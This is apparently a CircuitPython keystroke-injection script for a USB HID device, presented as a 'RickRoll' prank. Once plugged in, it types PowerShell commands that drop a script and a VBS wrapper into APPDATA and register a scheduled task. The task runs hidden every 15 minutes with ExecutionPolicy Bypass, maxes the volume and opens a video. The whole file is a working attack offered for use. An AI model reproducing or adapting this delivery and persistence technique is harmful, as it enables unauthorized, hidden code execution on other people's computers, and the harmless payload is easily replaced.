import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode

time.sleep(2)
kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

# abre o PowerShell pela caixa Executar
kbd.send(Keycode.WINDOWS, Keycode.R)
time.sleep(0.6)
layout.write("powershell\n")
time.sleep(1.5)

# grava rr.ps1, cria o wrapper rr.vbs e registra a tarefa (a cada 15 min)
linhas = [
    '$p="$env:APPDATA\\rr.ps1"',
    '$v="$env:APPDATA\\rr.vbs"',
    'Set-Content $p \'if ((Get-Random -Minimum 1 -Maximum 5) -eq 1){$w=New-Object -ComObject WScript.Shell;1..50|%{$w.SendKeys([char]175)};Start-Process "https://www.youtube.com/watch?v=dQw4w9WgXcQ"}\'',
    'Set-Content $v (\'CreateObject("WScript.Shell").Run "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File ""\' + $p + \'""", 0, False\')',
    '$a=New-ScheduledTaskAction -Execute "wscript.exe" -Argument (\'"\' + $v + \'"\')',
    '$t=New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 15)',
    'Register-ScheduledTask -TaskName "RickRollPrank" -Action $a -Trigger $t -Force',
]

for ln in linhas:
    layout.write(ln)
    kbd.send(Keycode.ENTER)
    time.sleep(0.2)
